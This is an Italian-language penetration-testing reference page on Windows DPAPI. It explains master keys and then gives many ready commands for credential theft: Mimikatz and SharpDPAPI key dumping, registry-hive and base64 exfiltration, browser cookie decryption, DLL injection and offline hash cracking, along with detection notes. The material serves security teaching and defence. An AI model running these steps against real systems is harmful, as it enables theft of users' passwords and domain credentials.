# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - Estrazione delle password

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>Cos'è DPAPI

L'API di protezione dei dati (DPAPI) viene utilizzata principalmente nel sistema operativo Windows per la **crittografia simmetrica delle chiavi private asimmetriche**, sfruttando i segreti dell'utente o del sistema come importante fonte di entropia. Questo approccio semplifica la crittografia per gli sviluppatori, consentendo loro di crittografare i dati usando una chiave derivata dai segreti di accesso dell'utente oppure, nel caso della crittografia di sistema, dai segreti di autenticazione del dominio del sistema, eliminando così la necessità per gli sviluppatori di gestire autonomamente la protezione della chiave di crittografia.

Il modo più comune per usare DPAPI è tramite le funzioni **`CryptProtectData` e `CryptUnprotectData`** , che consentono alle applicazioni di crittografare e decrittografare i dati usando il contesto di sicurezza del processo attualmente connesso. Per impostazione predefinita, i dati possono essere decrittografati solo dallo stesso utente o contesto di sistema che li ha crittografati.<sup>[[2]](#references)[[3]](#references)</sup>

Queste funzioni accettano anche un parametro facoltativo di **entropia** , utilizzato durante la crittografia e la decrittografia. Per decrittografare i dati protetti con entropia facoltativa è necessario usare lo stesso valore di entropia.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Generazione delle chiavi utente

DPAPI deriva dalle credenziali dell'utente un valore specifico per l'utente (spesso chiamato **prechiave**). Il metodo esatto di derivazione dipende dall'account e dalla versione del sistema operativo. Ad esempio, Impacket prova un percorso HMAC-SHA1 basato sull'hash SHA-1 della password in UTF-16LE, un altro basato sull'hash MD4/NT della password e un percorso derivato con PBKDF2-SHA256 per gli utenti protetti. Ecco perché gli strumenti offline spesso possono derivare il materiale necessario sia dalla password in chiaro sia da un hash NT disponibile.<sup>[[2]](#references)[[10]](#references)</sup>

Questo è particolarmente interessante perché, se un aggressore riesce a ottenere l'hash della password dell'utente, può:

- **Decrittografare qualsiasi dato crittografato con DPAPI** usando la chiave di quell'utente, senza dover contattare alcuna API
- Provare a **decifrare la password** offline, tentando di generare la chiave DPAPI valida

DPAPI mantiene una o più **chiavi master** per ogni utente, invece di crearne una nuova per ogni blob protetto. Ogni chiave master ha un **GUID** (identificatore univoco globale) e un blob crittografato registra quale chiave master lo protegge.<sup>[[2]](#references)</sup>

I file delle chiavi master sono archiviati nella directory **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** , dove `{SID}` è l'identificatore di sicurezza dell'utente. Il file della chiave master contiene materiale protetto dalla **prechiave** dell'utente e, per gli utenti di dominio, materiale di ripristino protetto da una **chiave di backup del dominio**.<sup>[[2]](#references)</sup>

Si noti che la **chiave di dominio usata per crittografare la chiave master risiede nei controller di dominio e non cambia mai**; pertanto, se un aggressore ha accesso al controller di dominio, può recuperare la chiave di backup del dominio e decrittografare le chiavi master di tutti gli utenti del dominio.<sup>[[2]](#references)</sup>

Gli header dei blob crittografati contengono il **GUID della chiave master** usata per crittografare i dati.

> [!TIP]
> I blob crittografati con DPAPI iniziano con **`01 00 00 00`**

Trova le chiavi master:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Ecco come appare un insieme di chiavi master di un utente:

![Che cos’è DPAPI - Generazione delle chiavi utente: ecco come appare un insieme di chiavi master di un utente](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Generazione delle chiavi macchina/sistema

Questa chiave viene usata dalla macchina per crittografare i dati. Si basa sul **segreto LSA DPAPI_SYSTEM**, una chiave speciale accessibile solo all’utente SYSTEM. Questa chiave viene usata per crittografare i dati che devono essere accessibili al sistema stesso, come le credenziali a livello di macchina o i segreti a livello di sistema.<sup>[[2]](#references)</sup>

Nota che queste chiavi **non hanno un backup di dominio** , quindi sono accessibili solo localmente:

- **Mimikatz** può accedervi scaricando i segreti LSA con il comando: `mimikatz lsadump::secrets`
- Il segreto è archiviato nel registro di sistema, quindi un amministratore può **modificare le autorizzazioni DACL per accedervi**. Il percorso nel registro è: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- È anche possibile estrarre i dati offline dagli hive del registro. Per esempio, come amministratore sul computer di destinazione, salva gli hive ed esfiltrali:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Poi, sul computer di analisi, recupera dagli hive il segreto LSA DPAPI_SYSTEM e usalo per decrittografare i blob DPAPI con ambito macchina (per esempio, le credenziali delle applicazioni protette dalla macchina o i profili Wi-Fi):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Esempio di DPAPI specifico di Veeam:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Dati protetti da DPAPI

Tra i dati personali protetti da DPAPI ci sono:

- Credenziali Windows
- Password e dati di compilazione automatica di Internet Explorer e Google Chrome
- Password degli account e-mail e FTP interni per applicazioni come Outlook e Windows Mail
- Password per cartelle condivise, risorse, reti wireless e Windows Vault, comprese le chiavi di crittografia
- Password per le connessioni Desktop remoto, .NET Passport e chiavi private per vari scopi di crittografia e autenticazione
- Password di rete gestite da Credential Manager e dati personali nelle applicazioni che usano CryptProtectData, come Skype, MSN Messenger e altre
- Blob crittografati all’interno del registro
- ...

I dati protetti dal sistema includono:
- Password Wi-Fi
- ...

Le password delle attività pianificate sono una questione distinta relativa ai segreti LSA. Un’attività registrata con il [tipo di accesso tramite password](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) può archiviare una password per il ripristino dell’account amministratore/SYSTEM locale; un’attività S4U o con token interattivo non dimostra che sia stata salvata una password. Il principal e il tipo di accesso di un’attività sono indicatori più affidabili del solo nome dell’account usato per eseguirla.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Opzioni di estrazione della chiave master

- Se l’utente dispone dei privilegi di amministratore di dominio, può accedere alla **chiave di backup del dominio** per decrittare tutte le chiavi master degli utenti del dominio:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Con i privilegi di amministratore locale, è possibile **accedere alla memoria di LSASS** per estrarre le chiavi master DPAPI di tutti gli utenti connessi e la chiave SYSTEM.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Se l’utente dispone dei privilegi di amministratore locale, può accedere al **segreto LSA DPAPI_SYSTEM** per decrittare le chiavi master del computer:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Se si conosce la password o l’hash NTLM dell’utente, è possibile **decrittare direttamente le chiavi master dell’utente**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Se si è connessi a una sessione come utente, è possibile chiedere al DC la **chiave di backup per decrittare le chiavi master tramite RPC**. Se si è amministratori locali e l’utente ha effettuato l’accesso, è possibile **rubare il suo token di sessione** per farlo:

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Elencare Vault

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Accedere ai dati crittografati con DPAPI

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Trovare dati crittografati con DPAPI

I **file protetti** degli utenti si trovano comunemente in:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Controllare anche sostituendo `\Roaming\` con `\Local\` nei percorsi sopra indicati.

Esempi di enumerazione:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) può trovare blob crittografati con DPAPI nel file system, nel registro e nei blob B64:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Si noti che [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (dello stesso repository) può essere usato per decrittare dati sensibili come i cookie, protetti da DPAPI.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Ricette rapide per Chromium/Edge/Electron (SharpChrome)

- Utente corrente, decrittazione interattiva degli accessi e dei cookie salvati (funziona anche con i cookie associati all’app di Chrome 127+, perché la chiave aggiuntiva viene recuperata da Credential Manager dell’utente quando l’esecuzione avviene nel contesto dell’utente):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Analisi offline quando si dispone solo dei file. Estrarre prima la chiave di stato AES da "Local State" del profilo, quindi usarla per decrittare il database dei cookie:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Analisi di triage remota o a livello di dominio quando si dispone della chiave di backup DPAPI del dominio (PVK) e dei privilegi di amministratore sull’host di destinazione:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Se si dispone di una prechiave/chiave credenziale DPAPI dell’utente (da LSASS), è possibile evitare il cracking della password e decrittare direttamente i dati del profilo:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Note
- Le versioni più recenti di Chrome/Edge possono memorizzare alcuni cookie usando la crittografia "App-Bound". La decrittazione offline di questi specifici cookie non è possibile senza la chiave App-Bound aggiuntiva; eseguire SharpChrome nel contesto dell’utente di destinazione per recuperarla automaticamente. Vedere il post del blog sulla sicurezza di Chrome citato qui sotto.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Accedere alle chiavi e ai dati

- **Usa SharpDPAPI** per recuperare credenziali dai file crittografati con DPAPI della sessione corrente:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Ottieni informazioni sulle credenziali** , come i dati crittografati e il guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Accedi alle masterkey**:

Decritta la masterkey di un utente richiedendo la **chiave di backup del dominio** tramite RPC:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

Lo strumento **SharpDPAPI** supporta anche questi argomenti per la decrittazione delle masterkey (nota che è possibile usare `/rpc` per ottenere la chiave di backup del dominio, `/password` per usare una password in chiaro oppure `/pvk` per specificare un file con la chiave privata DPAPI del dominio...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Decritta i dati usando una masterkey**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

Lo strumento **SharpDPAPI** supporta anche questi argomenti per la decrittazione di `credentials|vaults|rdg|keepass|triage|blob|ps` (nota che è possibile usare `/rpc` per ottenere la chiave di backup del dominio, `/password` per usare una password in chiaro, `/pvk` per specificare un file con la chiave privata DPAPI del dominio, `/unprotect` per usare la sessione dell'utente corrente...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Uso diretto di una prekey/credkey DPAPI (non serve la password)

Se riesci a scaricare LSASS, Mimikatz spesso espone una chiave DPAPI per ogni accesso, utilizzabile per decrittare le masterkey dell'utente senza conoscere la password in chiaro. Passa questo valore direttamente allo strumento:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Decritta alcuni dati usando la **sessione dell'utente corrente**:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Decrittazione offline con Impacket dpapi.py

Se disponi del SID e della password dell'utente vittima (o dell'hash NT), puoi decrittare le masterkey DPAPI e i blob di Credential Manager interamente offline usando dpapi.py di Impacket.<sup>[[10]](#references)[[11]](#references)</sup>

- Individua gli artefatti sul disco:
  - Blob di Credential Manager: %APPDATA%\Microsoft\Credentials\<hex>
  - Masterkey corrispondente: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Se gli strumenti di trasferimento file non funzionano bene, codifica i file in base64 sull'host e copia l'output:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Decritta la masterkey con il SID e la password/l'hash dell'utente:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Usa la masterkey decrittata per decrittare il blob delle credenziali:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Questo flusso di lavoro recupera spesso credenziali di dominio salvate da applicazioni che usano Windows Credential Manager, compresi gli account amministrativi (ad es. `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Gestione dell'entropia facoltativa («entropia di terze parti»)

Alcune applicazioni passano un valore aggiuntivo di **entropia** a `CryptProtectData`. Senza questo valore non è possibile decrittare il blob, anche se si conosce la masterkey corretta. Pertanto, ottenere l'entropia è essenziale quando si prendono di mira credenziali protette in questo modo (ad es. Microsoft Outlook e alcuni client VPN).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) è una DLL in modalità utente che aggancia le funzioni DPAPI all'interno del processo di destinazione e registra in modo trasparente qualsiasi entropia facoltativa fornita. L'esecuzione di EntropyCapture in modalità **iniezione di DLL** contro processi come `outlook.exe` o `vpnclient.exe` genera un file che associa ogni buffer di entropia al processo chiamante e al blob. L’entropia acquisita può essere fornita in seguito a **SharpDPAPI** (`/entropy:`) o a **Mimikatz** (`/entropy:<file>`) per decrittografare i dati.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Craccare le masterkey offline (Hashcat e DPAPISnoop)

Microsoft ha introdotto un formato di masterkey **context 3** a partire da Windows 10 v1607 (2016). `hashcat` v6.2.6 (dicembre 2023) ha aggiunto le modalità hash **22100** (masterkey DPAPI v1 context ), **22101** (context 1) e **22102** (context 3), consentendo di craccare le password degli utenti direttamente dal file masterkey sfruttando la GPU. Gli aggressori possono quindi eseguire attacchi con dizionario o brute-force senza interagire con il sistema di destinazione.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) automatizza il processo:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

Lo strumento può anche analizzare i blob di Credential e Vault, decrittografarli con le chiavi craccate ed esportare le password in chiaro.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Accedere ai dati di altri computer

In **SharpDPAPI e SharpChrome** è possibile specificare l'opzione **`/server:HOST`** per accedere ai dati di un computer remoto. Naturalmente, è necessario poter accedere a quel computer e, nell'esempio seguente, si suppone che la **chiave di backup della crittografia del dominio sia nota**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Connessione al database del server di report SSRS

In un host SQL Server Reporting Services (SSRS), `RSReportServer.config` può contenere un `<Dsn>` crittografato per il database del server di report.<sup>[[15]](#references)</sup> SSRS protegge queste impostazioni di connessione con una **chiave a livello di computer locale**; le credenziali per le origini dati esterne dei report sono invece crittografate nel database del server di report con la relativa chiave simmetrica.<sup>[[14]](#references)</sup>

Nel caso descritto, l'aggressore ha estratto `Dsn` e ha tentato di decrittografare i byte decodificati da Base64 con `ProtectedData.Unprotect` e l'ambito `LocalMachine`.<sup>[[13]](#references)</sup>

Con accesso in lettura al file di configurazione SSRS sul computer che lo ha protetto, individuare il percorso effettivo dell'istanza e controllare il valore. Il percorso dell'esempio si riferisce a SSRS 2017 e versioni successive; la protezione a livello di computer non richiede il contesto dell'account del servizio SSRS.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Un `Dsn` vuoto o assente non offre nulla da decrittografare con questo metodo.<sup>[[15]](#references)</sup> Una stringa di connessione decrittografata **non** contiene necessariamente una password riutilizzabile: SSRS può usare il proprio account di servizio, oppure un account di dominio configurato può avere impostazioni separate `LogonUser`, `LogonDomain` e `LogonCred`.<sup>[[15]](#references)</sup> Copiare soltanto il valore crittografato su un altro computer non fornisce a quest'ultimo la chiave di protezione dell'host di origine.<sup>[[14]](#references)</sup>

Per altri metodi di accesso a SQL Server, consulta [Penetration testing di MSSQL](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Altri strumenti

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) è uno strumento che automatizza l'estrazione di tutti gli utenti e i computer dalla directory LDAP e l'estrazione della chiave di backup del controller di dominio tramite RPC. Lo script risolve quindi gli indirizzi IP di tutti i computer e usa smbclient su ciascuno per recuperare tutti i blob DPAPI di tutti gli utenti e decrittografare ogni elemento con la chiave di backup del dominio.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

Dall'elenco dei computer estratto da LDAP è possibile individuare ogni sottorete, anche se non la si conosceva !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) può estrarre automaticamente i segreti protetti da DPAPI. La versione 2.x ha introdotto:<sup>[[9]](#references)</sup>

* Raccolta parallela di blob da centinaia di host
* Analisi delle masterkey **context 3** e integrazione automatica con Hashcat per il cracking
* Supporto per i cookie crittografati «App-Bound» di Chrome (vedere la sezione successiva)
* Una nuova modalità **`--snapshot`** per interrogare ripetutamente gli endpoint e confrontare i blob appena creati 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) è un parser C# per file masterkey/credenziali/vault, in grado di generare formati Hashcat/JtR e, facoltativamente, avviare automaticamente il cracking. Supporta integralmente i formati di masterkey macchina e utente fino a Windows 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Rilevamenti comuni

- Accesso ai file in `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` e in altre directory correlate a DPAPI.
    - In particolare da una condivisione di rete come **C$** o **ADMIN$**.
- Utilizzo di **Mimikatz**, **SharpDPAPI** o strumenti simili per accedere alla memoria di LSASS o scaricare le masterkey.
- Evento **4662**: *È stata eseguita un'operazione su un oggetto* – correlabile con l'accesso all'oggetto **`BCKUPKEY`** .
- Evento **4673/4674** quando un processo richiede *SeTrustedCredManAccessPrivilege* (Gestione credenziali)

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Vulnerabilità e cambiamenti dell'ecosistema 2023-2025

* **CVE-2023-36004 – Spoofing del canale sicuro di Windows DPAPI** (novembre 2023). Un aggressore con accesso alla rete poteva indurre un membro del dominio a recuperare una chiave di backup DPAPI malevola, consentendo di decrittare le masterkey degli utenti. Corretta nell'aggiornamento cumulativo di novembre 2023: gli amministratori devono assicurarsi che i controller di dominio e le workstation siano completamente aggiornati.<sup>[[4]](#references)</sup>
* La crittografia dei cookie «App-Bound» di **Chrome 127** (luglio 2024) ha sostituito la protezione legacy basata solo su DPAPI con una chiave aggiuntiva archiviata nel **Gestione credenziali** dell'utente. La decrittazione offline dei cookie richiede ora sia la masterkey DPAPI sia la **chiave app-bound avvolta con GCM**. SharpChrome v2.3 e DonPAPI 2.x sono in grado di recuperare la chiave aggiuntiva quando vengono eseguiti nel contesto dell'utente.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Caso di studio: Zscaler Client Connector – Entropia personalizzata derivata dal SID

Zscaler Client Connector archivia diversi file di configurazione in `C:\ProgramData\Zscaler` (ad es. `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Ogni file è crittografato con **DPAPI (ambito macchina)** , ma il fornitore fornisce **entropia personalizzata** , *calcolata in fase di esecuzione* anziché archiviata su disco.<sup>[[1]](#references)</sup>

L'entropia viene ricostruita a partire da due elementi:

1. Un segreto codificato direttamente in `ZSACredentialProvider.dll`.
2. Il **SID** dell'account Windows a cui appartiene la configurazione.

L'algoritmo implementato dalla DLL è equivalente a:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Poiché il segreto è incorporato in una DLL leggibile dal disco, **qualsiasi utente malintenzionato locale con privilegi SYSTEM può rigenerare l'entropia per qualsiasi SID** e decrittografare i blob offline:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

La decrittografia restituisce l'intera configurazione JSON, inclusi tutti i **controlli della postura del dispositivo** e i relativi valori attesi: informazioni molto preziose per tentare di aggirare i controlli lato client.

> SUGGERIMENTO: gli altri artefatti crittografati (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) sono protetti con DPAPI **senza** entropia (`16` byte a zero). Possono quindi essere decrittografati direttamente con `ProtectedData.Unprotect` una volta ottenuti i privilegi SYSTEM.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Synacktiv – Ci si dovrebbe fidare dello zero trust? Aggirare i controlli di postura di Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [Segreti DPAPI. Analisi della sicurezza e recupero dei dati in DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Leggere segreti crittografati con DPAPI usando Mimikatz e C++](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Vulnerabilità di spoofing di Windows DPAPI (Data Protection Application Programming Interface)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Migliorare la sicurezza dei cookie di Chrome su Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: semplice estrazione dell'entropia DPAPI facoltativa](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Note di rilascio di hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – repository GitHub](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – pagina del progetto su PyPI](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: abuso delle ACL di AD, cracking di KeePassXC Argon2 e decrittografia DPAPI fino ai privilegi di amministratore del controller di dominio](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – utilizzo e opzioni](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI nel mondo reale: uso dell'IA negli attacchi reali alle organizzazioni](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - Archiviare dati crittografati del server di report](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
